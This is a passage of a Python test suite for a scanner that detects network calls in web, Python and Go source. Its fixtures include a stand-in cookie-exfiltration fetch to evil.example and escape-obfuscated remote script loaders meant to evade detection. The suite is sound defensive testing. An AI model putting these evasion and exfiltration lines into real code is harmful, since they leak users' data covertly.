        for evil in ["from/*" + "*//*" * 24, "import" + " " * 20000 + "x", "import" + "//\n" * 20000 + "x",
                     "from" + "/**/" * 20000, "import(" + "/* */" * 20000]:
            for pattern in (kit.ABSOLUTE_IMPORT, kit.ESCAPED_IMPORT):
                with self.subTest(evil=evil[:12], pattern=pattern.pattern[:20]):
                    start = time.monotonic()
                    pattern.search(evil)
                    self.assertLess(time.monotonic() - start, 0.5)
        # Comments still count as gaps.
        self.assertTrue(kit.ABSOLUTE_IMPORT.search('import /* a ** b */ // c\n ( /**/ "https://cdn.example.com/x.js")'))

    def test_tight_module_imports_and_image_set(self):
        # Codex security review on #33 (23ed2ee).
        for rel, source in [("src/app.js", 'import"https://cdn.example.com/x.js";'),
                            ("src/app.js", 'export * from"https://cdn.example.com/x.js";'),
                            ("src/app.js", 'import/* c */"https://cdn.example.com/x.js";'),
                            ("src/s.css", 'a{background-image:image-set("https://cdn.example.com/x.png" 1x)}'),
                            ("src/s.css", "a{background-image:-webkit-image-set('a.png' 1x, '//cdn.example.com/x.png' 2x)}")]:
            with self.subTest(source=source):
                for stale in ("src/app.js", "src/s.css"):
                    (self.repo / stale).unlink(missing_ok=True)
                self.flags(rel, source + "\n", "absolute-url cdn.example.com")
        # Codex on #33 (1eaef4c): a ")" inside a candidate or a type() descriptor ends nothing.
        for source in ['a{background-image:image-set("local(1).png" 1x, "https://cdn.example.com/x.png" 2x)}',
                       'a{background-image:image-set("a.avif" type("image/avif"), "https://cdn.example.com/x.png" 1x)}',
                       # Codex on #33 (16d5d8c): a ")" inside a CSS comment ends nothing either.
                       'a{background-image:image-set(/* ) */ "https://cdn.example.com/x.png" 1x)}']:
            with self.subTest(source=source):
                self.flags("src/s.css", source + "\n", "absolute-url cdn.example.com")
        (self.repo / "src/s.css").unlink()
        # Codex on #33 (16d5d8c): a line comment between the keyword and the literal.
        for source in ['import // CDN module\n"https://cdn.example.com/x.js";',
                       'export * from // CDN\n"https://cdn.example.com/x.js";']:
            with self.subTest(source=source):
                (self.repo / "src/app.js").unlink(missing_ok=True)
                self.flags("src/app.js", source + "\n", "absolute-url cdn.example.com")
        (self.repo / "src/app.js").unlink()
        self.assertEqual(self.clean("src/app.js", 'import x from"./local.js";\n'), 1)
        self.assertEqual(self.clean("src/app.js", 'import x from // see "https://docs.example.com"\n"./local.js";\n'), 1)

    def test_script_tag_attributes_and_svelte_handlers(self):
        # Codex on #33 (781ce81).
        for rel, source in [("src/i.html", '<script data-note=">">fetch("https://evil.example/x")</script>'),
                            ("src/c.svelte", '<button on:click={() => fetch("https://evil.example/x")}>Load</button>'),
                            ("src/c.svelte", '<button onclick={() => fetch(url)}>Load</button>'),
                            # Codex on #33 (6de6e66): a "}" in a regex or comment doesn't close it.
                            ("src/c.svelte", '<button on:click={() => /}/.test(value) && fetch(url)}>x</button>'),
                            ("src/c.svelte", '<button on:click={() => /* } */ fetch(url)}>x</button>'),
                            ("src/c.svelte", "<button on:click={() => ('}', fetch(url))}>x</button>")]:
            with self.subTest(source=source):
                for stale in ("src/i.html", "src/c.svelte"):
                    (self.repo / stale).unlink(missing_ok=True)
                self.flags(rel, source + "\n", "fetch")
        (self.repo / "src/c.svelte").unlink()
        self.assertEqual(self.clean("src/c.svelte", '<button on:click={() => load("x")}>Load</button>\n'), 1)

    def test_relative_prefix_concatenation(self):
        self.config["same_origin_fetch"] = True
        self.assertEqual(self.clean("src/app.js", "fetch('/api/' + route, {cache: 'no-store'});\n"), 1)
        # Codex on #33 (86590fe): an operator that can replace the prefixed value fails closed.
        for arg in ("'/api/' + route ? 'https://evil.example/x' : '/fallback'", "'/api/' + route && externalUrl",
                    "'/api/' + a || b", "'/api/' + a ?? b"):
            with self.subTest(arg=arg):
                self.flags("src/app.js", f"fetch({arg});\n", "fetch")
        for arg in ("'/api/' + (ok ? 'a' : 'b')", "'/api/' + obj?.id", "'/api/' + f(a, b), {method: 'POST'}"):
            with self.subTest(arg=arg):
                self.assertEqual(self.clean("src/app.js", f"fetch({arg});\n"), 1)
        for arg in ("'/' + host", "'api' + rest", "base + '/api'"):
            with self.subTest(arg=arg):
                self.flags("src/app.js", f"fetch({arg});\n", "fetch")

    # --- Go ------------------------------------------------------------------------------------

    def test_go_http_clients_fail(self):
        self.flags("src/main.go", 'package main\nimport "net/http"\nfunc f() { http.Get("x") }\n', "http.Get")
        self.flags("src/main.go", 'package main\nimport (\n\th "net/http"\n)\nvar c = &h.Client{}\n', "http.Client")
        self.flags("src/main.go", 'package main\nimport "net"\nfunc f() { net.Dial("tcp", "x") }\n', "net.Dial")
        self.flags("src/main.go", 'package main\nimport . "net/http"\n', "net/http dot-import")

    def test_go_local_server_passes(self):
        self.assertEqual(self.clean("src/main.go", 'package main\nimport "net/http"\n'
                                    '// http.Get would be a client\nfunc main() { http.ListenAndServe("127.0.0.1:8080", nil) }\n'), 1)

    # --- Allowlist ------------------------------------------------------------------------------

    def test_allowlist_line_clears_only_its_path_and_match(self):
        self.write("src/serve.py", "import http.server\nimport socketserver\n")
        self.config["allow"] = [{"path": "src/serve.py", "match": "http.server", "reason": "local preview server"},
                                {"path": "src/serve.py", "match": "socketserver", "reason": "local preview server"}]
        self.assertEqual(self.run_module(), 1)
        self.write("src/other.py", "import http.server\n")
        with self.assertRaises(kit.KitError) as caught:
            self.run_module()
        self.assertIn("src/other.py", str(caught.exception))
        self.assertNotIn("src/serve.py", str(caught.exception))

    def test_allowlist_folder_entry(self):
        self.write("src/site/a.html", '<a href="https://chatgpt.com/x">plan</a>\n')
        self.config["allow"] = [{"path": "src/site/", "match": "absolute-url chatgpt.com", "reason": "hosted plan link"}]
        self.assertEqual(self.run_module(), 1)

    def test_allowlist_needs_a_reason_and_known_keys(self):
        self.write("src/a.py", "import socket\n")
        for entry in ({"path": "src/a.py", "match": "socket"}, {"path": "src/a.py", "match": "socket", "reason": " "},
                      {"path": "src/a.py", "match": "socket", "reason": "r", "extra": 1}, "src/a.py socket"):
            with self.subTest(entry=entry):
                self.config["allow"] = [entry]
                with self.assertRaises(kit.KitError) as caught:
                    self.run_module()
                self.assertIn("allow", str(caught.exception))

    def test_unused_allowlist_line_warns(self):
        self.write("src/a.py", "x = 1\n")
        self.config["allow"] = [{"path": "src/a.py", "match": "socket", "reason": "was needed"}]
        outcome = self.run_module()
        self.assertEqual(outcome["cases"], 1)
        self.assertIn("unused", outcome["warnings"][0])

    # --- Configuration and scope ---------------------------------------------------------------

    def test_paths_are_required_exist_and_stay_inside(self):
        for paths in ([], None, "src", ["missing"], ["../outside"], ["/etc"], [""]):
            with self.subTest(paths=paths):
                self.config = {"paths": paths}
                with self.assertRaises(kit.KitError):
                    self.run_module()

    def test_unknown_adapter_key_fails(self):
        self.write("src/a.py", "x = 1\n")
        self.config["same_origin"] = True   # a typo must not silently do nothing
        with self.assertRaises(kit.KitError):
            self.run_module()

    def test_nothing_to_check_fails(self):
        self.write("src/readme.txt", "hello\n")
        with self.assertRaises(kit.KitError) as caught:
            self.run_module()
        self.assertIn("no files", str(caught.exception))

    def test_files_outside_offline_paths_are_not_scanned(self):
        self.write("src/a.py", "x = 1\n")
        self.write("tools/sync.py", "import requests\n")
        self.assertEqual(self.run_module(), 1)

    def test_single_file_path(self):
        self.write("src/a.py", "import socket\n")
        self.write("src/b.py", "x = 1\n")
        self.config = {"paths": ["src/b.py"]}
        self.assertEqual(self.run_module(), 1)

    def test_symlink_under_offline_path_fails(self):
        self.write("elsewhere/net.py", "import socket\n")
        os.symlink(self.repo / "elsewhere", self.repo / "src/linked")
        self.write("src/a.py", "x = 1\n")
        self.flags("src/a.py", "x = 1\n", "src/linked", "symlink")

    def test_git_lfs_pointers_under_offline_paths_fail(self):
        # CI checks out without Git LFS, so a covered file committed through LFS is only its pointer
        # here; the real object, which a developer or build materializes, is never read (Codex
        # security review on #33, 505fbd8).
        oid = "oid sha256:" + "4d7a2146" * 8 + "\n"
        for rel, text in (
            ("src/payload.js", "version https://git-lfs.github.com/spec/v1\n" + oid + "size 42\n"),
            ("src/payload.js", "\n\nversion https://git-lfs.github.com/spec/v1\n" + oid + "size 42\n\n"),
            ("src/payload.js", "version https://hawser.github.com/spec/v1\n" + oid + "size 42\n"),
            ("src/payload.js", "version http://git-media.io/v/2\n" + oid + "size 42\n"),
            ("src/payload.js", "version https://git-lfs.github.com/spec/v1\r\n" + oid.replace("\n", "\r\n") + "size 42\r\n"),
            ("src/payload.js", "version https://git-lfs.github.com/spec/v1\n" + oid + "size 42\next-0-foo sha256:00\n"),
            ("src/tool.py", "version https://git-lfs.github.com/spec/v1\n" + oid + "size 42\n"),
            ("src/page.html", "version https://git-lfs.github.com/spec/v1\n" + oid + "size 42\n"),
            ("src/site.css", "version https://git-lfs.github.com/spec/v1\n" + oid + "size 42\n"),
            ("src/main.go", "version https://git-lfs.github.com/spec/v1\n" + oid + "size 42\n"),
        ):
            with self.subTest(rel=rel, text=text):
                self.write("src/a.py", "x = 1\n")
                try:
                    self.flags(rel, text, rel + ": git-lfs-pointer")
                finally:
                    (self.repo / rel).unlink()

    def test_git_lfs_extension_keys_of_any_name_fail(self):
        # git-lfs reads each line as key, one space, value, and takes any key it doesn't expect as an
        # extension when it starts "ext-<digit>-<word character>"; the rest of the key is never
        # checked. A pointer whose extension name has "_" or any other character passed on ac34cf0
        # (Codex security review on #33, 4904310100).
        oid = "oid sha256:" + "4d7a2146" * 8 + "\n"
        ext = " sha256:" + "0f" * 32 + "\n"
        for key in ("ext-0-foo_bar", "ext-1-Foo", "ext-9-_x", "ext-0-a.b", "ext-0-a+b/c", "ext-0-aé",
                    "ext-0-a\tb", "EXT-0-foo_bar"):
            text = "version https://git-lfs.github.com/spec/v1\n" + key + ext + oid + "size 42\n"
            with self.subTest(key=key):
                self.write("src/a.py", "x = 1\n")
                try:
                    self.flags("src/payload.js", text, "src/payload.js: git-lfs-pointer")
                finally:
                    (self.repo / "src/payload.js").unlink()
        with self.subTest(key="two extensions"):
            text = ("version https://git-lfs.github.com/spec/v1\next-0-foo_bar" + ext + "ext-1-baz~1" + ext
                    + oid + "size 42\n")
            self.flags("src/payload.js", text, "src/payload.js: git-lfs-pointer")

    def test_git_lfs_leading_whitespace_before_the_version_line_fails(self):
        # git-lfs trims surrounding whitespace from the whole pointer before reading its lines
        # (bytes.TrimSpace), so a space, tab or other whitespace before the version line still makes
        # a pointer it smudges. Those passed as ordinary JS on e632ab8 (Codex security review on #33,
        # 4905278984).
        oid = "oid sha256:" + "4d7a2146" * 8 + "\n"
        body = "version https://git-lfs.github.com/spec/v1\n" + oid + "size 42\n"
        for prefix in (" ", "\t", "  \t ", "\n \n\t", "\v", "\f", "\u00a0", "\u3000", " \r\n "):
            with self.subTest(prefix=prefix):
                self.write("src/a.py", "x = 1\n")
                try:
                    self.flags("src/payload.js", prefix + body, "src/payload.js: git-lfs-pointer")
                finally:
                    (self.repo / "src/payload.js").unlink()

    def test_git_lfs_decoys_pass(self):
        # Code that names the spec or an oid is ordinary code; a pointer for a file the module
        # doesn't read (an image) changes nothing.
        self.write("src/logo.png", "version https://git-lfs.github.com/spec/v1\noid sha256:" + "0" * 64 + "\nsize 9\n")
        self.assertEqual(self.clean("src/lfs.js",
                                    "// see https://git-lfs.github.com/spec/v1\n"
                                    "const pointer = 'version https://git-lfs.github.com/spec/v1\\noid sha256:' + oid;\n"
                                    "export const size = pointer.length;\n"), 1)
        self.assertEqual(self.clean("src/lfs.js",
                                    "version = 'https://git-lfs.github.com/spec/v1'\n"
                                    "oid = 'sha256:' + digest\n"), 1)
        # A pointer quoted in ordinary code: a line git-lfs couldn't read (indented, or no space)
        # means it isn't a pointer, whatever its other lines' keys are.
        self.assertEqual(self.clean("src/lfs.js",
                                    "export const pointer = `version https://git-lfs.github.com/spec/v1\n"
                                    "ext-0-foo_bar sha256:00\n"
                                    "oid sha256:${digest}\n"
                                    "size ${n}`;\n"
                                    "export default pointer;\n"), 1)
        # git-lfs trims only the pointer's ends: whitespace before a later line still makes it no pointer.
        self.assertEqual(self.clean("src/lfs.js",
                                    "version https://git-lfs.github.com/spec/v1\n"
                                    "\toid sha256:" + "0" * 64 + "\n"
                                    "size 9\n"), 1)
        self.assertEqual(self.clean("src/lfs.py",
                                    'POINTER = """version https://git-lfs.github.com/spec/v1\n'
                                    "oid sha256:%s\n"
                                    "size %d\n"
                                    '"""\n'
                                    "def pointer(digest, n):\n"
                                    "    return POINTER % (digest, n)\n"), 2)  # with lfs.js above

    # --- Wiring --------------------------------------------------------------------------------

    def test_production_suites_carry_it_as_optional(self):
        for name in ("kairos-v1", "kairos-records-v1"):
            with self.subTest(suite=name):
                policy = kit.read_json(ROOT / f"suites/{name}.json")["modules"]["offline-promise"]
                self.assertIs(policy.get("optional"), True)

    def test_undeclared_is_not_declared_and_gate_unchanged(self):
        suite = {"schema": 1, "profile": "p", "modules": {"offline-promise": {"optional": True}}}
        adapter = {"schema": 1, "profile": "p", "modules": {}}
        self.write("src/a.py", "import socket\n")
        report = kit.evaluate(self.repo, adapter, suite)
        self.assertEqual(report["modules"][0]["status"], "not-declared")

    def test_declared_through_evaluate_fails_the_gate(self):
        suite = {"schema": 1, "profile": "p", "modules": {"offline-promise": {"optional": True}}}
        adapter = {"schema": 1, "profile": "p", "modules": {"offline-promise": {"paths": ["src"]}}}
        self.write("src/a.py", "import socket\n")
        report = kit.evaluate(self.repo, adapter, suite)
        self.assertEqual(report["gate"], "failed")
        self.assertIn("socket", report["modules"][0]["reason"])
        self.write("src/a.py", "x = 1\n")
        self.assertEqual(kit.evaluate(self.repo, adapter, suite)["gate"], "passed")

    def test_dom_apis_given_a_literal_url_fail(self):
        for text in ["s.setAttribute('src', 'https://cdn.example.com/lib.js');\n",
                     "Object.assign(document.createElement('script'), { src: 'https://cdn.example.com/lib.js' });\n",
                     "new Audio('https://cdn.example.com/ding.mp3').play();\n",
                     "new Worker('https://cdn.example.com/w.js');\n",
                     "importScripts('https://cdn.example.com/lib.js');\n"]:
            with self.subTest(text=text):
                self.flags("src/app.js", text, "absolute-url cdn.example.com")

    def test_dom_apis_given_a_relative_url_pass(self):
        self.assertEqual(self.clean("src/app.js", "s.setAttribute('src', './lib.js');\nnew Audio('/ding.mp3');\n"
                                    "importScripts('lib.js');\nconst o = { src: 'a.png' };\n"), 1)

    def test_python_event_loop_connections_fail(self):
        for call in ("create_connection(lambda: P(), 'example.com', 80)", "create_server(lambda: P(), '0.0.0.0', 80)",
                     "create_datagram_endpoint(lambda: P(), remote_addr=('h', 53))", "sock_connect(s, ('h', 80))"):
            with self.subTest(call=call):
                self.flags("src/a.py", "import asyncio\nasync def m():\n    loop = asyncio.get_running_loop()\n"
                           f"    await loop.{call}\n", "asyncio loop." + call.split("(")[0])

    def test_python_create_connection_without_asyncio_passes(self):
        # A database pool's own create_connection is not the event loop's.
        self.assertEqual(self.clean("src/a.py", "def m(pool):\n    return pool.create_connection('db')\n"), 1)

    def test_go_other_stdlib_network_calls_fail(self):
        self.flags("src/main.go", 'package main\nimport "crypto/tls"\nfunc f() { tls.Dial("tcp", "x:443", nil) }\n', "tls.Dial")
        self.flags("src/main.go", 'package main\nimport "net"\nfunc f() { net.LookupHost("example.com") }\n', "net.LookupHost")
        self.flags("src/main.go", 'package main\nimport "net/smtp"\nfunc f() { smtp.SendMail("x:25", nil, "a", nil, nil) }\n',
                   "smtp.SendMail")

    def test_go_tls_config_passes(self):
        self.assertEqual(self.clean("src/main.go", 'package main\nimport "crypto/tls"\nvar c = &tls.Config{}\n'), 1)

    def test_global_qualified_and_quoted_dom_loaders_fail(self):
        # Codex security review on #33, 515de2d.
        for text in ["self.importScripts('https://cdn.example.com/lib.js');\n",
                     "globalThis.importScripts('https://cdn.example.com/lib.js');\n",
                     "new window.Worker('https://cdn.example.com/w.js');\n",
                     "new self.SharedWorker('https://cdn.example.com/w.js');\n",
                     "Object.assign(document.createElement('script'), {'src': 'https://cdn.example.com/lib.js'});\n",
                     'Object.assign(el, {"href": "https://cdn.example.com/a.css"});\n']:
            with self.subTest(text=text):
                self.flags("src/app.js", text, "absolute-url cdn.example.com")

    def test_global_qualified_and_quoted_dom_loaders_relative_pass(self):
        self.assertEqual(self.clean("src/app.js", "self.importScripts('lib.js');\nnew window.Worker('./w.js');\n"
                                    "Object.assign(el, {'src': 'a.png'});\nworker.importScripts2('https://x.example');\n"), 1)

    def test_python_create_connection_on_other_receiver_passes_with_asyncio(self):
        # Codex on #33, 515de2d: importing asyncio for unrelated work doesn't make a pool a loop.
        self.assertEqual(self.clean("src/a.py", "import asyncio\nasync def m(pool):\n    await asyncio.sleep(0)\n"
                                    "    return pool.create_connection('db')\n"), 1)

    def test_python_event_loop_receivers_fail(self):
        for body in ("asyncio.get_running_loop().create_connection(P, 'h', 80)",
                     "self.loop.create_connection(P, 'h', 80)",
                     "ev.create_server(P, 'h', 80)"):
            with self.subTest(body=body):
                self.flags("src/a.py", "import asyncio as aio\nev = aio.new_event_loop()\nasync def m(self):\n"
                           f"    await {body.replace('asyncio.', 'aio.')}\n", "asyncio loop.")

    def test_python_aliased_loop_getter_fails(self):
        # Codex on #33, 7a4b61a: a getter imported under another name still returns the loop.
        for body in ("await current().create_connection(P, 'example.com', 443)",
                     "ev = current()\n    await ev.create_connection(P, 'example.com', 443)"):
            with self.subTest(body=body):
                self.flags("src/a.py", "from asyncio import get_running_loop as current\nasync def m():\n"
                           f"    {body}\n", "asyncio loop.create_connection")

    def test_python_event_loop_dns_lookups_fail(self):
        # Codex security review on #33, 8b5b6ed: loop.getaddrinfo and getnameinfo resolve names.
        for head, body in [("import asyncio\n", "await asyncio.get_running_loop().getaddrinfo(host, 443)"),
                           ("import asyncio\n", "loop = asyncio.get_running_loop()\n    await loop.getnameinfo(('1.2.3.4', 80))"),
                           ("from asyncio import get_running_loop as current\n", "ev = current()\n    await ev.getaddrinfo(host, 443)")]:
            with self.subTest(body=body):
                self.flags("src/a.py", head + "async def m(host):\n    " + body + "\n", "asyncio loop.get")

    def test_python_getaddrinfo_on_other_receiver_passes(self):
        self.assertEqual(self.clean("src/a.py", "import asyncio\nasync def m(cache):\n    await asyncio.sleep(0)\n"
                                    "    return cache.getaddrinfo('h')\n"), 1)

    def test_python_aliased_non_getter_passes(self):
        self.assertEqual(self.clean("src/a.py", "import asyncio\nfrom db import get_pool as current\n"
                                    "async def m():\n    await asyncio.sleep(0)\n"
                                    "    return current().create_connection('db')\n"), 1)

    def test_go_lookup_port_passes(self):
        # Codex on #33, 515de2d: a numeric port is parsed without a resolver.
        self.assertEqual(self.clean("src/main.go", 'package main\nimport "net"\nfunc f() { net.LookupPort("tcp", "443") }\n'), 1)

    def test_go_resolver_lookups_fail(self):
        # Codex security review on #33, 515de2d.
        for call, needle in (('net.DefaultResolver.LookupHost(ctx, "example.com")', "net.DefaultResolver"),
                             ('(&net.Resolver{}).LookupIP(ctx, "ip", "example.com")', "net.Resolver")):
            with self.subTest(call=call):
                self.flags("src/main.go", f'package main\nimport "net"\nfunc f() {{ {call} }}\n', needle)

    # Ported from lyd/offline-promise-review-fixes (39ff587; fresh-context review, HO-LYD-20261202-4P34).
    def test_framework_bound_attributes_fail(self):
        for rel, text in [("src/a.jsx", "export const A = ({id}) => <img src={`https://example.com/${id}.png`} />;\n"),
                          ("src/a.jsx", "export const A = () => <img src={'https://example.com/a.png'} />;\n"),
                          ("src/a.svelte", '<img src={"https://example.com/a.png"} alt="">\n'),
                          ("src/a.vue", "<template><img :src=\"'https://example.com/a.png'\"></template>\n"),
                          ("src/a.vue", '<template><img :src="`https://example.com/${id}.png`"></template>\n')]:
            with self.subTest(rel=rel, text=text):
                self.flags(rel, text, "absolute-url example.com")

    def test_framework_bound_relative_attributes_pass(self):
        self.assertEqual(self.clean("src/a.jsx", "export const A = ({id}) => <img src={`/avatars/${id}.png`} />;\n"), 1)
        self.assertEqual(self.clean("src/a.vue", "<template><img :src=\"'./a.png'\"></template>\n"), 2)

    def test_methods_named_fetch_pass(self):
        for rel, text in [("src/a.ts", "class Repo { async fetch(id: string) { return this.db.get(id); } }\n"),
                          ("src/a.js", "export const store = { fetch(id) { return cache[id]; } };\n"),
                          ("src/a.ts", "interface Api { fetch(id: string): Promise<Item>; }\n"),
                          ("src/a.ts", "class Repo {\n  public fetch(id: string): Item {\n    return this.items[id];\n  }\n}\n")]:
            with self.subTest(text=text):
                for old in (self.repo / "src").iterdir():
                    old.unlink()
                self.assertEqual(self.clean(rel, text), 1)

    def test_optional_methods_named_fetch_pass(self):
        # Known false positive since 2026-12-03 (HO-LYD-20261202-4P34): a TypeScript optional member.
        for rel, text in [("src/a.ts", "interface Api { fetch?(id: string): Promise<Item>; }\n"),
                          ("src/a.ts", "abstract class Repo { fetch?(): void; }\n"),
                          ("src/a.ts", "class Repo {\n  fetch?(id: string) {\n    return this.items[id];\n  }\n}\n")]:
            with self.subTest(text=text):
                for old in (self.repo / "src").iterdir():
                    old.unlink()
                self.assertEqual(self.clean(rel, text), 1)

    def test_fetch_beside_an_optional_member_shape_still_fails(self):
        for text in ["go(); fetch?.(u);\n", "go();\nfetch ? (u) : fetch(v);\n",
                     "const f = c, g = fetch ? (u) : fetch;\n", "const g = c ? fetch : (u);\n",
                     "interface Api { fetch?(id: string): Promise<Item>; }\nfetch(u);\n"]:
            with self.subTest(text=text):
                self.flags("src/app.ts", text, "fetch")

    def test_nested_fetch_references_stay_linear(self):
        # Codex security review on #33 (d3beeb7): every fetch reference rescanned to its ")", so
        # nested optional-member shapes (fetch ? (0, fetch ? (...)) : v) and nested same-origin
        # calls (fetch('/api/' + (0, fetch(...)))) were quadratic: four depth-800 expressions took
        # 25 s. Measured as growth: four times the depth must cost well under the sixteen times a
        # quadratic scan would.
        import time
        def nested(depth, head, tail):
            e = "v"
            for _ in range(depth):
                e = head + e + tail
            return (e + ";\n") * 4
        def cost(run):
            start = time.monotonic()
            run()
            return time.monotonic() - start
        for head, tail, same_origin in [("fetch ? (0, ", ") : v", False), ("fetch('/api/' + (0, ", "))", True)]:
            with self.subTest(head=head):
                small = cost(lambda: kit._offline_web(nested(200, head, tail), same_origin, False, None, True))
                large = cost(lambda: kit._offline_web(nested(800, head, tail), same_origin, False, None, True))
                self.assertLess(large, 8 * small + 0.5)
        # The readings themselves are unchanged: a call inside the nest still fails.
        self.assertIn("fetch", kit._offline_web(nested(50, "fetch ? (0, ", ") : v") + "fetch(u);\n",
                                                False, False, None, True))
        self.assertIn("fetch", kit._offline_web("fetch('/api/' + (0, a) ? 'https://x' : y);\n",
                                                True, False, None, True))

    def test_fetch_calls_beside_a_colon_or_brace_still_fail(self):
        for text in ["const r = c ? fetch(u) : x;\n", "const r = c ?\n  fetch(u)\n  : x;\n",
                     "if (ok) { fetch(u) }\n", "const o = { r: fetch(u) };\n",
                     "go();\nfetch(u)\n{ done(); }\n"]:
            with self.subTest(text=text):
                self.flags("src/app.js", text, "fetch")

    def test_url_parsing_and_css_namespace_pass(self):
        self.assertEqual(self.clean("src/a.js", "const u = new URL('https://example.com/a?b=1');\n"
                                    "test(isValidUrl('https://example.com'));\n"), 1)
        self.assertEqual(self.clean("src/a.py", "normalize_url('https://example.com/x')\n"), 2)
        self.assertEqual(self.clean("src/a.css", "@namespace svg url(http://www.w3.org/2000/svg);\n"), 3)

    def test_css_url_after_namespace_and_uppercase_url_still_fail(self):
        self.flags("src/a.css", "@namespace svg url(http://www.w3.org/2000/svg);\n"
                   "a { background: url(https://example.com/a.png) }\n", "absolute-url example.com")
        self.flags("src/a.css", "a { background: URL(https://example.com/a.png) }\n", "absolute-url example.com")

    # --- Codex on #33 (058dca3) -------------------------------------------------------------------

    def test_parenthesised_plain_attribute_stays_relative(self):
        # Codex on #33 (058dca3): inside an ordinary quoted attribute "(" is text, so
        # href="(https://example.com)" is a relative path. Grouping only counts between two quotes
        # (a binding's JS) or before the quote.
        self.assertEqual(self.clean("src/i.html", '<a href="(https://example.com)">local</a>\n'), 1)
        (self.repo / "src/i.html").unlink()
        for source in ['<img :src="(\'https://example.com/a.png\')">', '<img src={(\'https://example.com/a.png\')} />',
                       '<a href="https://example.com">x</a>']:
            with self.subTest(source=source):
                (self.repo / "src/i.vue").unlink(missing_ok=True)
                self.flags("src/i.vue", source + "\n", "absolute-url example.com")
        (self.repo / "src/i.vue").unlink()

    def test_css_escaped_quote_inside_data_stylesheet(self):
        # Codex on #33 (058dca3): \" inside a CSS string is part of the value, not its end.
        self.flags("src/a.css", '@import url("d\\61 ta:text/css,@import%20\\"https%3A%2F%2Fevil.example/x.css\\"");\n',
                   "evil.example")
        (self.repo / "src/a.css").unlink()
        # Clean decoy: an escaped quote inside an ordinary local value.
        self.assertEqual(self.clean("src/a.css", 'a::after { content: "say \\"hi\\""; background: url("img/a.png") }\n'), 1)

    def test_js_escaped_resource_url_fails(self):
        # Codex security review on #33 (058dca3): JS decodes \x68 before the URL is loaded.
        for source in ["s.src='\\x68ttps://evil.example/payload.js'; document.head.append(s);\n",
                       "s.src = \"\\u0068ttps://evil.example/p.js\";\n",
                       "s.setAttribute('src', 'https\\x3a//evil.example/p.js');\n"]:
            with self.subTest(source=source):
                (self.repo / "src/a.js").unlink(missing_ok=True)
                self.flags("src/a.js", source, "evil.example")
        (self.repo / "src/a.js").unlink()
        # Clean decoys: escapes in ordinary strings, and an escaped relative path.
        self.assertEqual(self.clean("src/a.js", "const m = 'line\\nnext \\x41';\ns.src = './img\\x2fa.png';\n"), 1)

    def test_standalone_classic_script_this_fetch_fails(self):
        # Codex security review on #33 (058dca3): a .js file may be loaded as a classic script,
        # where top-level this is the global object.
        self.flags("src/a.js", "this.fetch('https://evil.example/leak?d=' + document.cookie);\n", "fetch")
        (self.repo / "src/a.js").unlink()
        # Clean decoys: a module (import/export), CommonJS, an .mjs file, and this inside a function.
        for rel, source in [("src/a.js", "import x from './x.js';\nthis.fetch(u);\n"),
                            ("src/a.js", "export const a = 1;\nthis.fetch(u);\n"),
                            ("src/a.js", "const x = require('./x');\nthis.fetch(u);\nmodule.exports = x;\n"),
                            ("src/a.mjs", "this.fetch(u);\n"),
                            ("src/a.js", "function f(){ return this.fetch(u); }\n")]:
            with self.subTest(rel=rel, source=source):
                for old in (self.repo / "src").iterdir():
                    old.unlink()
                self.assertEqual(self.clean(rel, source), 1)

    def test_js_escapes_read_lexer_free_octal_decoded_and_only_in_js_contexts(self):
        # Codex security review on #33 (571bc1a): an apostrophe in a comment or a regex paired with
        # the literal's opener, so its escapes were never decoded; Annex B octal (\150 is "h") was
        # not decoded at all.
        for rel, source in [("src/a.js", "/* user's loader */ s.src='\\x68ttps://evil.example/p.js';\n"),
                            ("src/a.js", "const r = /'/; s.src='\\x68ttps://evil.example/p.js';\n"),
                            ("src/a.js", "// it's here\ns.src='\\u0068ttps://evil.example/p.js';\n"),
                            ("src/a.js", "s.src='\\150ttps://evil.example/p.js';\n"),
                            ("src/a.js", "new Worker('\\150ttps://evil.example/w.js');\n"),
                            ("src/i.html", "<script>s.src='\\150ttps://evil.example/p.js'</script>\n"),
                            ("src/i.html", "<script>/* it's */ s.src='\\x68ttps://evil.example/p.js'</script>\n"),
                            ("src/i.html", "<img onerror=\"s.src='\\x68ttps://evil.example/p.js'\" src=a.png>\n")]:
            with self.subTest(rel=rel, source=source):
                for old in (self.repo / "src").iterdir():
                    old.unlink()
                self.flags(rel, source, "evil.example")
        # Codex on #33 (571bc1a): HTML attribute values don't take JS escapes, so href="\x68ttps://..."
        # is a relative path. Clean decoys: that, an escaped relative path, and octal-like text in
        # an ordinary string.
        for rel, source in [("src/i.html", '<a href="\\x68ttps://example.com">local</a>\n'),
                            ("src/i.html", "<a href='\\150ttps://example.com'>local</a>\n"),
                            ("src/a.js", "s.src = './img\\057a.png';\nconst m = 'tab\\011x \\101';\n")]:
            with self.subTest(rel=rel, source=source):
                for old in (self.repo / "src").iterdir():
                    old.unlink()
                self.assertEqual(self.clean(rel, source), 1)

    def test_classic_script_reading_needs_real_module_or_commonjs_evidence(self):
        # Codex on #33 (571bc1a): "imported()" is no import statement, and a bare require( is AMD
        # in a browser classic script just as often as CommonJS.
        for source in ["function imported() {}\nimported();\nthis.fetch('/api/leak');\n",
                       "function exported() {}\nexported();\nthis.fetch('/api/leak');\n",
                       "require(['dep'], cb);\nthis.fetch('https://evil.example/leak');\n"]:
            with self.subTest(source=source):
                (self.repo / "src/a.js").unlink(missing_ok=True)
                self.flags("src/a.js", source, "fetch")
        # Clean decoys: real import statements (spaced, braced, starred) and CommonJS exports.
        for source in ["import x from './x.js';\nthis.fetch(u);\n", "import{x}from'./x.js';\nthis.fetch(u);\n",
                       "import * as x from './x.js';\nthis.fetch(u);\n",
                       "const x = require('./x');\nthis.fetch(u);\nexports.y = 1;\n"]:
            with self.subTest(source=source):
                (self.repo / "src/a.js").unlink(missing_ok=True)
                self.assertEqual(self.clean("src/a.js", source), 1)

    def test_identifier_boundaries_jsx_attr_escapes_css_paren_escapes_and_linear_literals(self):
        # Codex on #33 (3e137f6): a combining mark continues an identifier, so export\u0301ed() is a
        # call and the classic-script reading stays (likewise module.exports\u0301).
        for source in ["function export\u0301ed() {}\nexport\u0301ed();\nthis.fetch('/api/leak');\n",
                       "var module = {};\nmodule.exports\u0301 = 1;\nthis.fetch('/api/leak');\n"]:
            with self.subTest(source=source):
                (self.repo / "src/a.js").unlink(missing_ok=True)
                self.flags("src/a.js", source, "fetch")
        # Codex security review on #33 (3e137f6): in an unquoted url(), "\)" is data, so the
        # remote import after it is in the data: stylesheet.
        self.flags("src/s.css", "@import url(data:text/css,/*\\)*/@import%20url%28https%3A%2F%2Fevil.example%2Fx.css%29);\n",
                   "evil.example")
        (self.repo / "src/s.css").unlink()
